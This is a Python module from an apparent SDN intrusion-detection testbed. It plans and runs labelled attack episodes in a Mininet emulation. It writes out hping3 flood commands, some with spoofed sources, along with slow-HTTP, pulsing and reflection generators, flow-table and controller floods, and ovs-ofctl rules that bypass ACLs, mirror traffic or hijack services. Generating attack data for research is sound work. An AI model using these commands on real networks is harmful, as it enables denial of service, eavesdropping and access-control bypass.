"""Attack episodes on the Mininet testbed: four classes (fig. 2.6), several kinds each (attack set v2).

Every episode has seeded random parameters (``plan_episode``) and is executed by ``run_episode``,
which writes attack_start / attack_end events with timestamps to the scenario log around the actual
execution; attack_end carries what the generators report they sent (``measured``). The kind of an
episode is assigned by ``kind_for``: within a class the kinds are taken in turn over the episodes of
consecutive runs, so that every kind gets about the same number of episodes in a series. The choice of
parameters is pure Python and unit-tested; execution needs Mininet, hping3, iperf3, ovs-ofctl and
attackgen.py (standard-library generators of this directory).

Classes and kinds (what each attack does to the network; the class is the target of the attack):

  DDoS -- traffic that exhausts a victim host or service (1-3 attackers):
    syn          TCP SYN flood, a new source port per packet (hping3 -S)
    syn_spoof    the same with random spoofed source addresses (hping3 -S --rand-source)
    udp          UDP flood, a new source port per packet (hping3 --udp)
    udp_fixed    volumetric UDP flood on one 5-tuple per attacker: after the first packet the
                 reactive rule forwards it at full rate and it fills the victim's access link
                 (hping3 --udp -k)
    icmp         ICMP echo flood (hping3 --icmp)
    http_flood   keep-alive HTTP GET flood on the victim's web service (port 8000; each answer is a
                 20 kB object), application layer (attackgen http-flood)
    slow_http    slow HTTP: hundreds of connections that send an incomplete request and one more
                 header line every few seconds (attackgen slow-http)
    pulse        low-rate pulsing UDP: short bursts at a high rate once a period (attackgen pulse;
                 shrew-type, Kuzmanovic & Knightly 2003)
    reflection   reflected, amplified UDP: requests with the victim's address as source are sent to
                 2-3 reflector hosts, which answer the victim with 8-25 times the bytes
                 (attackgen reflect-req / reflector)
  FlowTableSaturation -- distinct flows that fill the switches' flow tables (one attacker):
    burst        new 5-tuples at a high rate towards 3 hosts (hping3 -S -p ++1024)
    keepalive    new 5-tuples at a moderate rate, each sent again before the idle timeout, so that
                 the rules stay and the tables grow to their limit (attackgen keepalive)
  ControlPlaneFlood -- table misses that reach the controller as Packet-In and cannot be turned into
  a rule (1-2 attackers):
    unknown_dst  UDP to addresses no host has, random destination MACs and ports (attackgen
                 unknown-dst)
    arp          ARP requests for random addresses (attackgen arp)
  PolicyViolation -- the forwarding of a switch departs from the approved policy: rules that the
  controller did not install, or approved rules removed or changed (ovs-ofctl on the switch, i.e.
  access to the switch past the controller):
    acl_bypass      a rule above the approved ACL forwards attacker -> protected service, plus a
                    rule at the ACL's own priority that overlaps it with another action; the
                    attacker then pulls data from the service (iperf3 -R)
    rewrite_tunnel  the attacker connects to an unprotected port of the server; a rule rewrites the
                    destination port to the protected one and a second rule rewrites the answers
                    back (dynamic flow tunnelling, Porras et al. 2012); then data are pulled
    acl_tamper      the approved ACL drop of a protected service is deleted, or its action changed
                    to forward; then data are pulled; the ACL is restored at the end
    mirror          two rules copy every packet to and from a server to another host on its switch
                    (eavesdropping)
    hijack          rules redirect the web service of a host to another host on the same switch,
                    which answers in its name (rewritten addresses and port)
    blackhole       a drop rule cuts a service (port) or all traffic of a host

All rates, sizes and durations are drawn from the ranges below; the kinds and their ranges are the
experiment design of attack set v2 (stand/README.md, "Атаки").
"""
from __future__ import annotations

import json
import math
import os
import random
import re
import signal
import subprocess
import sys
import time
from dataclasses import dataclass, field
from typing import Any, Dict, List, Optional, Tuple

HERE = os.path.dirname(os.path.abspath(__file__))
ATTACKGEN = os.path.join(HERE, "attackgen.py")

ATTACK_SET = "v2"
ATTACK_CLASSES = ("DDoS", "FlowTableSaturation", "ControlPlaneFlood", "PolicyViolation")
KINDS = {
    "DDoS": ("syn", "syn_spoof", "udp", "udp_fixed", "icmp", "http_flood", "slow_http", "pulse", "reflection"),
    "FlowTableSaturation": ("burst", "keepalive"),
    "ControlPlaneFlood": ("unknown_dst", "arp"),
    "PolicyViolation": ("acl_bypass", "rewrite_tunnel", "acl_tamper", "mirror", "hijack", "blackhole"),
}
UNKNOWN_NET = "10.0.200.0/21"   # addresses no host has (control-plane flood targets)
PV_PRIORITY = 30010             # above the approved ACL (30000/30001 in the Ryu app)
PV_ACL_PRIORITY = 30000         # = priority of the approved ACL drop (same-priority conflict)
PV_TUNNEL_PRIORITY = 30005      # tunnel rules: above the ACL, so that the rewritten flow is not dropped
PV_RULE_PRIORITY = 20000        # mirror / hijack / blackhole: below the ACL, above the default goto
TUNNEL_PORTS = (2222, 4422, 6022, 8022)
HTTP_PORT, TCP_SINK_PORT, UDP_SINK_PORT = 8000, 5001, 5002   # flowgen.py services on every host
HIJACK_PORT = 8080
REFLECT_PORT = 53


@dataclass
class Episode:
    cls: str
    attackers: List[str]
    victim: Optional[str]
    duration: float
    params: Dict[str, Any] = field(default_factory=dict)


VARIANT_RE = re.compile(r"^(.+?)_([kr])(\d+)$")


def parse_kind(kind: Optional[str]) -> Tuple[Optional[str], Optional[int], Optional[int]]:
    """(base kind, number of attackers, number of reflectors) of a requested kind. The stress variants of the
    series v2x name a base kind with a suffix: burst_k2 / keepalive_k3 (k attackers of a flow-table
    saturation, each with its own targets, the drawn rate and table budget shared between them),
    syn_spoof_k4 / udp_k5 (k attackers of a DDoS, each at the drawn rate), unknown_dst_k3 (k attackers of
    a control-plane flood, the drawn rate shared), reflection_r4 (r reflectors). A plain kind gives
    (kind, None, None). Variants are taken only when requested explicitly (run_scenario.py --episodes);
    KINDS and kind_for, which draw the kinds of the recorded series, do not change, and a plain kind draws
    exactly the same episode as before."""
    m = VARIANT_RE.match(kind or "")
    if not m:
        return kind, None, None
    n = int(m.group(3))
    return m.group(1), (n if m.group(2) == "k" else None), (n if m.group(2) == "r" else None)


def kind_for(cls: str, seed: int, occurrence: int) -> str:
    """Kind of the occurrence-th episode (0-based) of class cls in the run with this seed: the kinds of
    a class are taken in turn, two steps per run, so that consecutive runs continue the cycle and every
    block of a few runs has every kind."""
    kinds = KINDS[cls]
    return kinds[(2 * int(seed) + int(occurrence)) % len(kinds)]


def _logu(rng: random.Random, lo: float, hi: float) -> float:
    return math.exp(rng.uniform(math.log(lo), math.log(hi)))


def _sorted_hosts(inventory: Dict) -> List[str]:
    return sorted(inventory["hosts"], key=lambda n: (len(n), n))


def _same_switch(inventory: Dict, h: str) -> List[str]:
    sw = inventory["hosts"][h]["switch"]
    return [x for x in _sorted_hosts(inventory) if x != h and inventory["hosts"][x]["switch"] == sw]


def plan_episode(cls: str, inventory: Dict, rng: random.Random, duration: float,
                 kind: Optional[str] = None) -> Episode:
    """Seeded random parameters of one attack episode (kind: from kind_for; None = drawn)."""
    if cls not in KINDS:
        raise ValueError("unknown attack class %r" % cls)
    kind = kind or rng.choice(KINDS[cls])
    base, n_k, n_r = parse_kind(kind)
    if base not in KINDS[cls]:
        raise ValueError("kind %r is not a kind of %s" % (kind, cls))
    ep = _plan_episode(cls, inventory, rng, duration, base, n_k, n_r)
    if kind != base:
        ep.params["variant"] = kind
    return ep


def _plan_episode(cls: str, inventory: Dict, rng: random.Random, duration: float, kind: str,
                  n_k: Optional[int] = None, n_r: Optional[int] = None) -> Episode:
    hosts = _sorted_hosts(inventory)
    if cls == "DDoS":
        victim = rng.choice(hosts)
        others = [h for h in hosts if h != victim]
        if kind == "reflection":
            attackers = rng.sample(others, 1)
            rest = [h for h in others if h not in attackers]
            reflectors = rng.sample(rest, min(len(rest), n_r or rng.randint(2, 3)))
            return Episode(cls, attackers, victim, duration,
                           dict(kind=kind, rate_pps=round(_logu(rng, 1000, 6000)), amp=round(rng.uniform(8, 25), 1),
                                size=48, port=REFLECT_PORT, reflectors=reflectors))
        n_att = min(n_k, len(others)) if n_k else rng.randint(1, min(2 if kind == "pulse" else 3, len(others)))
        attackers = rng.sample(others, n_att)
        if kind in ("syn", "syn_spoof", "udp", "icmp"):
            p = dict(kind=kind, rate_pps=round(_logu(rng, 2000, 20000)), dport=rng.choice([80, 443, 53, 8000]),
                     size=rng.choice([0, 64, 512]))
        elif kind == "udp_fixed":
            # UDP services that no background flow uses (the sinks of flowgen.py count what they get)
            p = dict(kind=kind, rate_pps=round(_logu(rng, 2000, 15000)), dport=rng.choice([53, 123, 161, 8000]),
                     size=rng.choice([512, 1024, 1400]), sports=[rng.randrange(1024, 65535) for _ in attackers])
        elif kind == "http_flood":
            p = dict(kind=kind, conns=rng.randint(10, 40), rate_rps=round(_logu(rng, 200, 1500)), port=HTTP_PORT)
        elif kind == "slow_http":
            p = dict(kind=kind, conns=rng.randint(100, 500), open_rate=round(_logu(rng, 20, 100)),
                     interval_s=round(rng.uniform(5, 9), 1), port=HTTP_PORT)
        else:  # pulse
            p = dict(kind=kind, burst_pps=round(_logu(rng, 10000, 30000)), on_s=round(rng.uniform(0.1, 0.3), 2),
                     period_s=round(rng.uniform(1.0, 2.0), 2), size=1000, dport=rng.choice([53, 123, 161]))
        return Episode(cls, attackers, victim, duration, p)
    if cls == "FlowTableSaturation":
        # k attackers (variant burst_k2 ...): each with its own targets among the other hosts; the drawn rate
        # of new flows and the table budget are shared between them (_start_episode), so that the load on
        # the switches is that of one attacker and what changes is the number of sources to answer to
        attackers = rng.sample(hosts, min(n_k, len(hosts) - 1)) if n_k else [rng.choice(hosts)]
        by: Dict[str, List[str]] = {}
        for a in attackers:
            pool = [h for h in hosts if h not in attackers]
            by[a] = rng.sample(pool, min(3, len(pool))) if kind == "burst" else rng.sample(pool, min(rng.randint(2, 4), len(pool)))
        targets: List[str] = []
        for a in attackers:
            targets += [t for t in by[a] if t not in targets]
        if kind == "burst":
            p = dict(kind=kind, new_flows_per_s=round(_logu(rng, 300, 3000)), targets=targets)
        else:
            p = dict(kind=kind, new_flows_per_s=round(_logu(rng, 150, 500)),
                     max_flows=int(round(_logu(rng, 8000, 25000), -2)), refresh_s=round(rng.uniform(4, 7), 1),
                     targets=targets)
        if len(attackers) > 1:
            p["targets_by"] = by
        return Episode(cls, attackers, by[attackers[0]][0], duration, p)
    if cls == "ControlPlaneFlood":
        n_att = min(n_k, len(hosts)) if n_k else rng.randint(1, min(2, len(hosts)))
        attackers = rng.sample(hosts, n_att)
        if kind == "unknown_dst":
            return Episode(cls, attackers, None, duration,
                           dict(kind=kind, rate_pps=round(_logu(rng, 500, 5000)), net=UNKNOWN_NET))
        host_net = inventory["hosts"][hosts[0]]["ip"].rsplit(".", 1)[0] + ".0/24"
        return Episode(cls, attackers, None, duration,
                       dict(kind=kind, rate_pps=round(_logu(rng, 500, 5000)), targets=[host_net, UNKNOWN_NET]))
    # PolicyViolation
    protected = inventory.get("protected") or []
    if kind in ("acl_bypass", "rewrite_tunnel", "acl_tamper"):
        if not protected:
            raise ValueError("%s needs a protected service in the inventory" % kind)
        svc = rng.choice(protected)
        server, port = svc["host"], int(svc.get("tcp_dst", 22))
        allowed = set(svc.get("allow_from", []))
        attacker = rng.choice([h for h in hosts if h != server and h not in allowed])
        p = dict(kind=kind, subtype=kind, server=server, port=port, switch=inventory["hosts"][server]["switch"],
                 exfil_mbps=round(_logu(rng, 1.0, 20.0), 3))
        if kind == "acl_bypass":
            p["priority"] = PV_PRIORITY
        elif kind == "rewrite_tunnel":
            p.update(priority=PV_TUNNEL_PRIORITY, via_port=rng.choice(TUNNEL_PORTS))
        else:
            p["mode"] = rng.choice(["delete", "modify"])
        return Episode(cls, [attacker], server, duration, p)
    paired = [h for h in hosts if _same_switch(inventory, h)]
    if kind in ("mirror", "hijack"):
        victim = rng.choice(paired)
        attacker = rng.choice(_same_switch(inventory, victim))
        p = dict(kind=kind, subtype=kind, switch=inventory["hosts"][victim]["switch"], priority=PV_RULE_PRIORITY)
        if kind == "hijack":
            p.update(port=HTTP_PORT, attacker_port=HIJACK_PORT)
        return Episode(cls, [attacker], victim, duration, p)
    victim = rng.choice(hosts)
    scope = rng.choice(["service", "host"])
    p = dict(kind=kind, subtype=kind, switch=inventory["hosts"][victim]["switch"], priority=PV_RULE_PRIORITY,
             scope=scope)
    if scope == "service":
        p["proto"], p["port"] = rng.choice([("tcp", HTTP_PORT), ("tcp", TCP_SINK_PORT), ("udp", UDP_SINK_PORT)])
    return Episode(cls, [], victim, duration, p)


# ----------------------------------------------------------------- commands
def hping_cmd(ep: Episode, dst_ip: str, attacker_index: int = 0) -> str:
    """hping3 command of the hping3 kinds (DDoS syn/syn_spoof/udp/udp_fixed/icmp, FTS burst)."""
    p = ep.params
    kind = p.get("kind")
    if ep.cls == "DDoS":
        interval = "-i u%d" % max(1, int(1e6 / p["rate_pps"]))
        if kind in ("syn", "syn_spoof"):
            spoof = " --rand-source" if kind == "syn_spoof" else ""
            return "hping3 -S -p %d %s -d %d%s -q %s" % (p["dport"], interval, p["size"], spoof, dst_ip)
        if kind == "udp":
            return "hping3 --udp -p %d %s -d %d -q %s" % (p["dport"], interval, max(p["size"], 64), dst_ip)
        if kind == "udp_fixed":
            # -k keeps the source port: one 5-tuple per attacker, forwarded by one reactive rule
            sport = p["sports"][attacker_index % len(p["sports"])]
            return "hping3 --udp -k -s %d -p %d %s -d %d -q %s" % (sport, p["dport"], interval, p["size"], dst_ip)
        if kind == "icmp":
            return "hping3 --icmp %s -d %d -q %s" % (interval, p["size"], dst_ip)
    if ep.cls == "FlowTableSaturation" and kind in (None, "burst"):
        # "-p ++1024" increments the destination port per packet and hping3 changes the source port per
        # packet by default, so every packet is a new 5-tuple and gets a new reactive rule
        interval = "-i u%d" % max(1, int(1e6 / p["new_flows_per_s"]))
        return "hping3 -S -p ++1024 %s -q %s" % (interval, dst_ip)
    raise ValueError("no hping3 command for %s %s" % (ep.cls, kind))


def attackgen_cmd(mode: str, stats: str, **opts) -> str:
    """Command line of attackgen.py (options with underscores become --dashes)."""
    parts = ["python3", ATTACKGEN, mode, "--stats", stats]
    for k, v in opts.items():
        if v is None:
            continue
        parts += ["--" + k.replace("_", "-"), ("%g" % v) if isinstance(v, float) else str(v)]
    return " ".join(parts)


def _ofctl(cmd: str, switch: str, flow: str) -> List[str]:
    return ["ovs-ofctl", "-O", "OpenFlow13"] + (["--strict"] if cmd != "add-flow" else []) + [cmd, switch, flow]


def pv_flow_cmds(ep: Episode, inventory: Dict) -> List[List[str]]:
    """ovs-ofctl commands that inject the rules of a policy-violation episode (all cookie 0, i.e. not
    installed by the controller). acl_tamper: see pv_tamper_cmds."""
    p = ep.params
    kind = p.get("kind", p.get("subtype", "acl_bypass"))
    hosts = inventory["hosts"]
    sw = p["switch"]
    if kind == "acl_bypass":
        att, srv = hosts[ep.attackers[0]], hosts[p["server"]]
        bypass = ("table=0,priority=%d,cookie=0x0,tcp,nw_src=%s,nw_dst=%s,tp_dst=%d,actions=output:%d"
                  % (p["priority"], att["ip"], srv["ip"], p["port"], srv["port"]))
        shadow = ("table=0,priority=%d,cookie=0x0,ip,nw_src=%s,nw_dst=%s,actions=output:%d"
                  % (PV_ACL_PRIORITY, att["ip"], srv["ip"], srv["port"]))
        return [_ofctl("add-flow", sw, bypass), _ofctl("add-flow", sw, shadow)]
    if kind == "rewrite_tunnel":
        att, srv = hosts[ep.attackers[0]], hosts[p["server"]]
        fwd = ("table=0,priority=%d,cookie=0x0,tcp,nw_src=%s,nw_dst=%s,tp_dst=%d,actions=set_field:%d->tcp_dst,"
               "output:%d" % (p["priority"], att["ip"], srv["ip"], p["via_port"], p["port"], srv["port"]))
        rev = ("table=0,priority=%d,cookie=0x0,tcp,nw_src=%s,tp_src=%d,nw_dst=%s,actions=set_field:%d->tcp_src,"
               "goto_table:1" % (p["priority"], srv["ip"], p["port"], att["ip"], p["via_port"]))
        return [_ofctl("add-flow", sw, fwd), _ofctl("add-flow", sw, rev)]
    if kind == "mirror":
        srv, tap = hosts[ep.victim], hosts[ep.attackers[0]]
        return [_ofctl("add-flow", sw, "table=0,priority=%d,cookie=0x0,ip,nw_dst=%s,actions=output:%d,goto_table:1"
                       % (p["priority"], srv["ip"], tap["port"])),
                _ofctl("add-flow", sw, "table=0,priority=%d,cookie=0x0,ip,nw_src=%s,actions=output:%d,goto_table:1"
                       % (p["priority"], srv["ip"], tap["port"]))]
    if kind == "hijack":
        v, m = hosts[ep.victim], hosts[ep.attackers[0]]
        to_m = ("table=0,priority=%d,cookie=0x0,tcp,nw_dst=%s,tp_dst=%d,actions=set_field:%s->eth_dst,"
                "set_field:%s->ip_dst,set_field:%d->tcp_dst,output:%d"
                % (p["priority"], v["ip"], p["port"], m["mac"], m["ip"], p["attacker_port"], m["port"]))
        from_m = ("table=0,priority=%d,cookie=0x0,tcp,nw_src=%s,tp_src=%d,actions=set_field:%s->eth_src,"
                  "set_field:%s->ip_src,set_field:%d->tcp_src,goto_table:1"
                  % (p["priority"], m["ip"], p["attacker_port"], v["mac"], v["ip"], p["port"]))
        return [_ofctl("add-flow", sw, to_m), _ofctl("add-flow", sw, from_m)]
    if kind == "blackhole":
        v = hosts[ep.victim]
        if p["scope"] == "service":
            m = "%s,nw_dst=%s,tp_dst=%d" % (p["proto"], v["ip"], p["port"])
        else:
            m = "ip,nw_dst=%s" % v["ip"]
        return [_ofctl("add-flow", sw, "table=0,priority=%d,cookie=0x0,%s,actions=drop" % (p["priority"], m))]
    if kind == "acl_tamper":
        return []
    raise ValueError("unknown policy-violation kind %r" % kind)


def pv_del_cmds(ep: Episode, inventory: Dict) -> List[List[str]]:
    """Commands that remove the injected rules again (matched strictly: match and priority)."""
    out = []
    for cmd in pv_flow_cmds(ep, inventory):
        flow = cmd[-1]
        fields = [f for f in flow.split(",") if not f.startswith("cookie=")]
        # everything before "actions=" is the match (with table and priority)
        i = next(k for k, f in enumerate(fields) if f.startswith("actions="))
        out.append(_ofctl("del-flows", cmd[-2], ",".join(fields[:i])))
    return out


def acl_match(ep: Episode, inventory: Dict) -> str:
    srv = inventory["hosts"][ep.params["server"]]
    return "table=0,priority=%d,tcp,nw_dst=%s,tp_dst=%d" % (PV_ACL_PRIORITY, srv["ip"], ep.params["port"])


def pv_tamper_cmds(ep: Episode, inventory: Dict, cookie: Optional[str] = None) -> Dict[str, List[List[str]]]:
    """acl_tamper: the commands that remove or change the approved ACL drop and those that restore it
    (with the cookie the controller gave it, so that it is the approved rule again)."""
    m = acl_match(ep, inventory)
    sw = ep.params["switch"]
    if ep.params["mode"] == "delete":
        attack = [_ofctl("del-flows", sw, m)]
        restore = [_ofctl("add-flow", sw, "%s%s,actions=drop" % (m, ",cookie=%s" % cookie if cookie else ""))]
    else:
        attack = [_ofctl("mod-flows", sw, m + ",actions=goto_table:1")]
        restore = [_ofctl("mod-flows", sw, m + ",actions=drop")]
    return {"attack": attack, "restore": restore}


def parse_cookie(dump: str, priority: Optional[int] = None) -> Optional[str]:
    """cookie=0x... of the first rule in ovs-ofctl dump-flows output (with this priority and no source
    address in the match, i.e. the ACL drop and not its allow entries)."""
    for line in dump.splitlines():
        line = line.strip()
        if not line.startswith("cookie="):
            continue
        if priority is not None and (" priority=%d," % priority not in line or "nw_src=" in line):
            continue
        return line.split(",", 1)[0].split("=", 1)[1]
    return None


# ----------------------------------------------------------------- execution
def _popen(node, cmd: str):
    return node.popen(["bash", "-c", cmd], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)


def _read_json(path: str) -> Optional[Dict]:
    try:
        with open(path) as fh:
            return json.load(fh)
    except (OSError, ValueError):
        return None


class _Run(object):
    """Processes, cleanup and statistics files of one running episode (executes what it is told)."""

    def __init__(self, net, workdir: str, aid_hint: int):
        self.net = net
        self.procs: List[Any] = []            # (host, Popen, attackgen?)
        self.cleanup: List[List[str]] = []
        self.node_cmds: List[Any] = []        # (host, command) run at the end
        self.stats: Dict[str, str] = {}       # label -> stats file
        self.workdir = workdir
        self.tag = "ep%03d" % aid_hint
        os.makedirs(workdir, exist_ok=True)

    def stats_file(self, label: str) -> str:
        path = os.path.join(self.workdir, "%s_%s.json" % (self.tag, label))
        try:
            os.remove(path)
        except OSError:
            pass
        self.stats[label] = path
        return path

    def start(self, host: str, cmd: str, gen: bool = False) -> None:
        self.procs.append((host, _popen(self.net.get(host), cmd), gen))

    def ovs(self, cmd: List[str]) -> None:
        subprocess.check_call(cmd)

    def host_cmd(self, host: str, cmd: str) -> None:
        self.net.get(host).cmd(cmd)

    def on_end(self, host: Optional[str], cmd) -> None:
        if host is None:
            self.cleanup.append(cmd)
        else:
            self.node_cmds.append((host, cmd))

    def acl_cookie(self, switch: str, match: str) -> Optional[str]:
        # dump-flows takes no priority: list the rules of the match, keep the one with the ACL's priority
        loose = ",".join(f for f in match.split(",") if not f.startswith("priority="))
        dump = subprocess.run(["ovs-ofctl", "-O", "OpenFlow13", "dump-flows", switch, loose],
                              stdout=subprocess.PIPE, stderr=subprocess.DEVNULL, universal_newlines=True).stdout
        return parse_cookie(dump, PV_ACL_PRIORITY)

    def pause(self, s: float) -> None:
        time.sleep(s)


class _DryRun(_Run):
    """Records the commands of an episode instead of running them (catalogue, tests)."""

    def __init__(self, tag: str = "ep"):
        self.lines: List[str] = []
        self.stats = {}
        self.tag = tag

    def stats_file(self, label: str) -> str:
        return "attacks/%s_%s.json" % (self.tag, label)

    def start(self, host: str, cmd: str, gen: bool = False) -> None:
        self.lines.append("%s: %s" % (host, cmd))

    def ovs(self, cmd: List[str]) -> None:
        self.lines.append("root: " + " ".join(cmd))

    def host_cmd(self, host: str, cmd: str) -> None:
        self.lines.append("%s: %s" % (host, cmd))

    def on_end(self, host: Optional[str], cmd) -> None:
        self.lines.append("%s (в конце): %s" % ("root" if host is None else host, " ".join(cmd) if host is None
                                               else cmd))

    def acl_cookie(self, switch: str, match: str) -> Optional[str]:
        return "<cookie>"

    def pause(self, s: float) -> None:
        pass


def episode_commands(ep: Episode, inventory: Dict, seed: int, tag: str = "ep") -> List[str]:
    """The commands run_episode runs for this episode, as text (host: command)."""
    r = _DryRun(tag)
    _start_episode(inventory, ep, seed, r)
    return r.lines


def _start_episode(inventory: Dict, ep: Episode, seed: int, r: _Run) -> None:
    hosts = inventory["hosts"]
    p = ep.params
    kind = p.get("kind")
    dur = float(ep.duration) + 5            # generators stop by themselves a little after the episode
    if ep.cls == "DDoS":
        vip = hosts[ep.victim]["ip"]
        if kind in (None, "syn", "syn_spoof", "udp", "udp_fixed", "icmp"):
            for i, a in enumerate(ep.attackers):
                r.start(a, hping_cmd(ep, vip, i))
        elif kind == "http_flood":
            for a in ep.attackers:
                r.start(a, attackgen_cmd("http-flood", r.stats_file(a), dst=vip, port=p["port"], conns=p["conns"],
                                         rate=float(p["rate_rps"]), duration=dur), gen=True)
        elif kind == "slow_http":
            for i, a in enumerate(ep.attackers):
                r.start(a, attackgen_cmd("slow-http", r.stats_file(a), dst=vip, port=p["port"], conns=p["conns"],
                                         open_rate=float(p["open_rate"]), interval=float(p["interval_s"]),
                                         seed=seed * 100 + i, duration=dur), gen=True)
        elif kind == "pulse":
            for a in ep.attackers:
                r.start(a, attackgen_cmd("pulse", r.stats_file(a), dst=vip, dport=p["dport"], size=p["size"],
                                         burst_rate=float(p["burst_pps"]), on=float(p["on_s"]),
                                         period=float(p["period_s"]), duration=dur), gen=True)
        elif kind == "reflection":
            for rf in p["reflectors"]:
                r.start(rf, attackgen_cmd("reflector", r.stats_file("refl_" + rf), bind=hosts[rf]["ip"],
                                          port=p["port"], amp=float(p["amp"])), gen=True)
            r.pause(0.3)
            refl = ",".join("%s/%s/%d" % (hosts[rf]["ip"], hosts[rf]["mac"], p["port"]) for rf in p["reflectors"])
            a = ep.attackers[0]
            r.start(a, attackgen_cmd("reflect-req", r.stats_file(a), iface="%s-eth0" % a, rate=float(p["rate_pps"]),
                                     victim_ip=vip, reflectors=refl, size=p["size"], seed=seed * 100,
                                     duration=dur), gen=True)
        else:
            raise ValueError(kind)
    elif ep.cls == "FlowTableSaturation":
        by = p.get("targets_by") or {ep.attackers[0]: (p.get("targets") or [ep.victim])}
        k = max(1, len(by))                   # k attackers share the drawn rate and table budget (variants _k2 ...)
        for a, targets in by.items():
            if kind in (None, "burst"):
                per = dict(p)
                per["new_flows_per_s"] = max(1.0, p["new_flows_per_s"] / k / len(targets))
                sub = Episode(ep.cls, ep.attackers, ep.victim, ep.duration, per)
                for tgt in targets:
                    r.start(a, hping_cmd(sub, hosts[tgt]["ip"]))
            else:
                r.start(a, attackgen_cmd("keepalive", r.stats_file(a), dst=",".join(hosts[t]["ip"] for t in targets),
                                         new_rate=float(p["new_flows_per_s"]) / k, max_flows=max(1, int(p["max_flows"]) // k),
                                         refresh=float(p["refresh_s"]), duration=dur), gen=True)
    elif ep.cls == "ControlPlaneFlood":
        for i, a in enumerate(ep.attackers):
            rate = float(p["rate_pps"]) / len(ep.attackers)
            if kind == "arp":
                cmd = attackgen_cmd("arp", r.stats_file(a), iface="%s-eth0" % a, rate=rate, src_ip=hosts[a]["ip"],
                                    targets=",".join(p["targets"]), seed=seed * 100 + i, duration=dur)
            else:
                cmd = attackgen_cmd("unknown-dst", r.stats_file(a), iface="%s-eth0" % a, rate=rate,
                                    src_ip=hosts[a]["ip"], net=p["net"], seed=seed * 100 + i, duration=dur)
            r.start(a, cmd, gen=True)
    elif ep.cls == "PolicyViolation":
        kind = kind or p.get("subtype", "acl_bypass")
        if kind == "acl_tamper":
            cmds = pv_tamper_cmds(ep, inventory, r.acl_cookie(p["switch"], acl_match(ep, inventory)))
            for cmd in cmds["attack"]:
                r.ovs(cmd)
            for cmd in cmds["restore"]:
                r.on_end(None, cmd)
        else:
            for cmd in pv_flow_cmds(ep, inventory):
                r.ovs(cmd)
            for cmd in pv_del_cmds(ep, inventory):
                r.on_end(None, cmd)
        if kind in ("acl_bypass", "rewrite_tunnel", "acl_tamper"):
            # protected service: a listener on the protected port that sends data to whoever connects
            r.host_cmd(p["server"], "iperf3 -s -D -p %d >/dev/null 2>&1" % p["port"])
            r.on_end(p["server"], "pkill -f 'iperf3 -s -D -p %d'" % p["port"])
            r.pause(0.5)
            d = max(1, int(math.ceil(ep.duration)))
            port = p["via_port"] if kind == "rewrite_tunnel" else p["port"]
            # exfiltration: reverse-mode iperf3 (server -> attacker) through the changed policy
            r.start(ep.attackers[0], "iperf3 -c %s -p %d -R -t %d -b %.3fM" % (
                hosts[p["server"]]["ip"], port, d, p["exfil_mbps"]))
        elif kind == "hijack":
            m = ep.attackers[0]
            r.start(m, attackgen_cmd("http-server", r.stats_file(m), bind=hosts[m]["ip"], port=p["attacker_port"]),
                    gen=True)
        elif kind == "mirror":
            # the tap records what it receives (promiscuous capture of the copied traffic)
            m = ep.attackers[0]
            r.start(m, "timeout %d tcpdump -i %s-eth0 -w /dev/null -q" % (int(math.ceil(ep.duration)) + 5, m))
    else:
        raise ValueError(ep.cls)


def _stop_episode(net, ep: Episode, r: _Run) -> Dict[str, Any]:
    for _host, proc, _gen in r.procs:
        if proc.poll() is None:
            try:
                proc.send_signal(signal.SIGTERM)
            except OSError:
                pass
    deadline = time.time() + 3.0
    for _host, proc, _gen in r.procs:
        try:
            proc.wait(timeout=max(0.1, deadline - time.time()))
        except Exception:
            try:
                proc.kill()
            except OSError:
                pass
    for cmd in r.cleanup:
        subprocess.call(cmd)
    for host, cmd in r.node_cmds:
        net.get(host).cmd(cmd)
    kind = ep.params.get("kind")
    if ep.cls in ("DDoS", "FlowTableSaturation") and kind in (None, "syn", "syn_spoof", "udp", "udp_fixed", "icmp",
                                                              "burst"):
        for a in ep.attackers:
            net.get(a).cmd("pkill -f hping3")
    measured = {}
    for label, path in r.stats.items():
        st = _read_json(path)
        if st is not None:
            measured[label] = {k: v for k, v in st.items() if k not in ("t_start", "t_end", "mode")}
    return measured


def run_episode(net, inventory: Dict, ep: Episode, scenario, seed: int, stop_evt=None, log=print,
                workdir: Optional[str] = None) -> None:
    """Execute one episode; attack_start is logged right after the attack processes are started,
    attack_end right after they are stopped (both with the clock of the scenario log), with what the
    generators report they sent (measured)."""
    workdir = workdir or os.path.join(os.path.dirname(os.path.abspath(getattr(scenario, "path", None) or ".")),
                                      "attacks")
    r = _Run(net, workdir, getattr(scenario, "_next_id", 0))
    aid = None
    measured: Dict[str, Any] = {}
    try:
        _start_episode(inventory, ep, seed, r)
        aid = scenario.attack_start(ep.cls, ep.attackers, ep.victim, ep.params)
        log("attack %d: %s %s -> %s for %.1f s %s" % (aid, ep.cls, ",".join(ep.attackers), ep.victim, ep.duration,
                                                      ep.params))
        t_end = time.time() + ep.duration
        while time.time() < t_end:
            if stop_evt is not None and stop_evt.is_set():
                break
            time.sleep(min(0.2, max(0.0, t_end - time.time())))
    finally:
        try:
            measured = _stop_episode(net, ep, r)
        finally:
            if aid is not None:
                scenario.attack_end(ep.cls, aid, measured=measured or None)


def describe(ep: Episode) -> str:
    return "%s(%s -> %s, %.0f s, %s)" % (ep.cls, ",".join(ep.attackers), ep.victim, ep.duration,
                                         " ".join("%s=%s" % kv for kv in sorted(ep.params.items())))


if __name__ == "__main__":       # print the commands of a few planned episodes (manual check)
    sys.path.insert(0, os.path.join(os.path.dirname(os.path.dirname(HERE)), "src"))
    from dt_catgard.collector.inventory import build_inventory, topology_from_args
    inv = json.loads(json.dumps(build_inventory(topology_from_args(sys.argv[1] if len(sys.argv) > 1 else "fig3_1"))))
    for cls in ATTACK_CLASSES:
        for j, kind in enumerate(KINDS[cls]):
            e = plan_episode(cls, inv, random.Random(j), 30.0, kind=kind)
            print(describe(e))
            if e.cls == "PolicyViolation":
                for c in (pv_tamper_cmds(e, inv)["attack"] if kind == "acl_tamper" else pv_flow_cmds(e, inv)):
                    print("   ", " ".join(c))
